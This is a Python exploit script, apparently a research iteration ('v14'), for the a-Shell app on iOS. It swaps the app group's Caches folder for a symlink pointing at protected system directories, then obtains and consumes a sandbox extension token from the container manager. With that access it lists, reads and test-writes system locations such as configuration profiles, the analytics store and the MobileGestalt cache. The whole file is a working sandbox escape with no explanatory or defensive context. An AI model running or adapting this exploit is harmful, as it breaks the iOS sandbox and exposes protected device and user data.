#!/usr/bin/env python3
# wqfiles_port.py v14 — Data/System + SystemGroup children deep dive
import os, sys, ctypes, shutil, stat

def p(*a): print(*a, flush=True)

GROUP_ID = "group.AsheKube.a-Shell"
GROUP_CONTAINER = "/private/var/mobile/Containers/Shared/AppGroup/92AF9389-16DE-4834-9D32-9B32AB0F8639"
CACHES = f"{GROUP_CONTAINER}/Library/Caches"

ROOTS = [
    "/private/var/containers/Data/System",
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles",
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.osanalytics",
    "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache",
]

FLAGS = [
    ("std_8000000000",    0x0000008000000000),
    ("legacy_8100000000", 0x0000008100000000),
    ("alt_800000000",     0x0000000800000000),
]

cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")

cm.container_query_create.restype = ctypes.c_void_p; cm.container_query_create.argtypes = []
cm.container_query_set_class.restype = None; cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.restype = None; cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.restype = None; cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.restype = None; cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype = ctypes.c_void_p; cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
cm.container_query_free.restype = None; cm.container_query_free.argtypes = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype = ctypes.c_char_p; cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
xpc.xpc_string_create.restype = ctypes.c_void_p; xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
sb.sandbox_extension_consume.restype = ctypes.c_int64; sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
sb.sandbox_extension_release.restype = ctypes.c_int; sb.sandbox_extension_release.argtypes = [ctypes.c_int64]

def cleanup():
    try:
        for _ in range(2):
            if os.path.islink(CACHES): os.unlink(CACHES)
            elif os.path.isdir(CACHES): shutil.rmtree(CACHES)
            elif os.path.exists(CACHES): os.unlink(CACHES)
            else: break
    except: pass

def make_symlink(target):
    cleanup()
    try:
        os.makedirs(os.path.dirname(CACHES), exist_ok=True)
        os.symlink(target, CACHES)
        return True
    except: return False

def query_token(flags):
    q = cm.container_query_create()
    if not q: return None
    try:
        ident = xpc.xpc_string_create(GROUP_ID.encode())
        cm.container_query_set_class(q, 7)
        cm.container_query_set_group_identifiers(q, ident)
        cm.container_query_operation_set_part(q, 3)
        cm.container_query_operation_set_flags(q, flags)
        r = cm.container_query_get_single_result(q)
        if not r: return None
        return cm.container_copy_sandbox_token(r)
    finally:
        cm.container_query_free(q)

def covered_path(tok):
    s = tok.decode('utf-8','replace') if isinstance(tok, bytes) else tok
    parts = s.split(';')
    return parts[-1] if len(parts) >= 5 else None

def acquire(target):
    if not make_symlink(target): return None, None, None
    for fname, fl in FLAGS:
        tok = query_token(fl)
        if tok:
            h = sb.sandbox_extension_consume(tok)
            if h >= 0: return h, tok, fname
    return None, None, None

def statline(path):
    try:
        st = os.lstat(path)
        return f"uid={st.st_uid} gid={st.st_gid} mode={oct(st.st_mode & 0o7777)}"
    except Exception as e:
        return f"stat-fail({e})"

def explore(path, depth=0, max_depth=2, budget=None):
    if budget is None: budget = [30]
    if budget[0] <= 0: return
    budget[0] -= 1
    ind = "  " * depth
    name = os.path.basename(path.rstrip('/')) or path
    p(f"\n{ind}┌─ {name}")
    p(f"{ind}│ path: {path}")
    p(f"{ind}│ stat: {statline(path)}")

    handle, tok, fname = acquire(path)
    if not handle:
        p(f"{ind}│ NO TOKEN")
        cleanup()
        return

    try:
        cp = covered_path(tok)
        p(f"{ind}│ token ({fname}, len={len(tok)}) covers: {cp}")

        try:
            items = os.listdir(path)
            p(f"{ind}│ listdir: {len(items)} items")
        except Exception as e:
            p(f"{ind}│ listdir: FAIL {e}")
            items = []

        for it in sorted(items)[:10]:
            fp = os.path.join(path, it)
            try:
                st = os.lstat(fp)
                kind = "D" if stat.S_ISDIR(st.st_mode) else ("L" if stat.S_ISLNK(st.st_mode) else "F")
                extra = ""
                if kind == "F" and st.st_size > 0:
                    try:
                        with open(fp, 'rb') as f: b = f.read(32)
                        extra = f" read✓({len(b)}b)"
                    except PermissionError as e: extra = f" read✗ e={e.errno}"
                    except Exception as e: extra = f" read✗ {e}"
                p(f"{ind}│   {kind} {it} uid={st.st_uid} size={st.st_size}{extra}")
            except Exception as e:
                p(f"{ind}│   ? {it}: {e}")

        testf = os.path.join(path, f".wq_w_{os.getpid()}")
        try:
            with open(testf, 'wb') as f: f.write(b"x")
            os.unlink(testf)
            p(f"{ind}│ WRITE: OK ✓")
        except PermissionError as e:
            hint = "EACCES(unix)" if e.errno==13 else ("EPERM(sandbox)" if e.errno==1 else f"e={e.errno}")
            p(f"{ind}│ WRITE: ✗ {hint}")
        except Exception as e:
            p(f"{ind}│ WRITE: ✗ {e}")

        if depth < max_depth:
            dirs_todo = []
            for it in sorted(items):
                if it.startswith('.'): continue
                fp = os.path.join(path, it)
                try:
                    st = os.lstat(fp)
                    if stat.S_ISDIR(st.st_mode): dirs_todo.append(fp)
                except: pass
            for sub in dirs_todo[:4]:
                if budget[0] <= 0: break
                explore(sub, depth+1, max_depth, budget)
    finally:
        sb.sandbox_extension_release(handle)
        cleanup()

def main():
    p("=== v14 ===")
    p(f"uid={os.getuid()}")
    cleanup()
    p("[0] cleanup")

    for root in ROOTS:
        p(f"\n{'═'*60}")
        p(f"### {root}")
        p(f"{'═'*60}")
        explore(root, depth=0, max_depth=2, budget=[30])

    p("\n=== done ===")

if __name__ == "__main__":
    main()
